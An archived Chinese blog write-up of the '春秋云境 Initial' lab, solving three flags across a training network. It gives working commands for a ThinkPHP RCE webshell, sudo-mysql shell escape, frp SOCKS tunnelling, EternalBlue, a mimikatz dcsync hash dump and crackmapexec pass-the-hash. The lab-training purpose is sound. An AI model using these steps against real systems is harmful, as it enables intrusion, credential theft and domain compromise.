---
title: 春秋云境-Initial
author: fault
blog_name: fault's blog - 风起青萍末，云梦烟水间
blog_url: https://fault.thisis.host/
source_url: https://fault.thisis.host/2024/08/06/initial
published_at: '2024-08-05'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- 总结 1
- 年终总结 1
- 比赛wp 4
- 渗透测试 4
- Web 2
- Java各种注入 1
- Java 10
- 春秋云境 3
- IOT 1
- 域相关 4
- 日常 1
- Crypto 2
summary: flag01 访问靶机后有如下 信息搜集 title图标一眼顶针tp，fscan扫出来是tp5.23 rce漏洞 写🐎然后蚁剑 蚁剑 无密码执行mysql 发现无密码执行mysql，利用这个执行命令 查找flag 1sudo
  mysql -e '\! find / -name
license: 版权归原作者所有
content_hash: sha256:2bd3370438219036a7a6f9e3a5393e307df0b845c566b3273b9709789e1dbb83
---

> **原文标题**：春秋云境-Initial
> **作者 / 博客**：fault（[fault's blog - 风起青萍末，云梦烟水间](https://fault.thisis.host/)）
> **原文链接**：<https://fault.thisis.host/2024/08/06/initial>
> **发布日期**：2024-08-05 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## flag01

访问靶机后有如下

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240129182851.png)

### 信息搜集

title图标一眼顶针tp，fscan扫出来是tp5.23 rce漏洞

![cf9c46dea116d1908ad7185111994eb.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/cf9c46dea116d1908ad7185111994eb.png)

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240806164304.png)

写🐎然后蚁剑

### 蚁剑

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240806164406.png)

### 无密码执行mysql

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240129184535.png)

发现无密码执行mysql，利用这个执行命令
查找flag

```shell
sudo mysql -e '\! find / -name flag*'
```

然后直接cat flag

```shell
sudo mysql -e '\! cat /root/flag/flag01.txt'
```

拿到第一段flag

```
flag01: flag{60b53231-
```

继续信息搜集

## flag02

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240129185340.png)

发现内网网段，直接fscan

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240129185600.png)

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240129185611.png)

fscan之后发现信呼OA，尝试进行内网穿透

### frp搭建

frpc.ini

```
[common]
server_addr = [服务器ip]
server_port = 7000

[socks5_to_2]
type = tcp
remote_port = 10088
plugin = socks5
```

在客户机启动

```shell
./frpc -c frpc.ini
```

frps.ini

```
[common]

Bind_addr = 0.0.0.0

bind_port = 7000
```

在服务器启动

```shell
./frps -c frps.ini
```

socks5连接

```
[服务器ip]:[remote_port]
[服务器ip]:10088
```

在这里我使用了proxifier来代理到全局

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240806163106.png)

然后同时使用

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240806170738.png)

来到我的kali

### 信呼OA – 172.22.1.18

admin/admin123登录后进行文件上传
得到

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240806165218.png)

然后直接蚁剑连接
连接上之后在C:/Users/Administrator/flag/flag02.txt发现flag，进行一个flag2的读取

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240806165259.png)

## flag03

### 永恒之蓝 – 172.22.1.21 -> 172.22.1.16

我们直接用proxychain4去启动msfconsole
然后丝滑小连招拿到蓝的meterpreter
通过dir C:/Users/Administrator发现这个机器上并没有flag，于是听晨曦✌说有可能是要pth去拿到DC那台机子的shell，所以flag3有可能在DC那里，然后直到这里我才发现flag02的提示说flag03在domain controller里
那我们直接抓哈希

```
load kiwi

kiwi_cmd "lsadump::dcsync /domain:xiaorang.lab /all /csv" exit
```

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240806172632.png)

这样我们就拿到了administrator的hash
之后我们直接使用kali中的

```
proxychains4 crackmapexec smb 172.22.1.2 -u administrator -H10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "dir"

proxychains crackmapexec smb 172.22.1.2 -u administrator -H10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

![image.png](https://fault-1315577519.cos.ap-nanjing.myqcloud.com/images/20240806172755.png)

这样我们就拿到了最后一部分flag
那么就到此为止啦

## 反思

其实按照自己的进度来说还是总体比较顺利，之前学域的时候顾着理论而没有注重实践，这个靶机的pth狠狠提醒了我一手
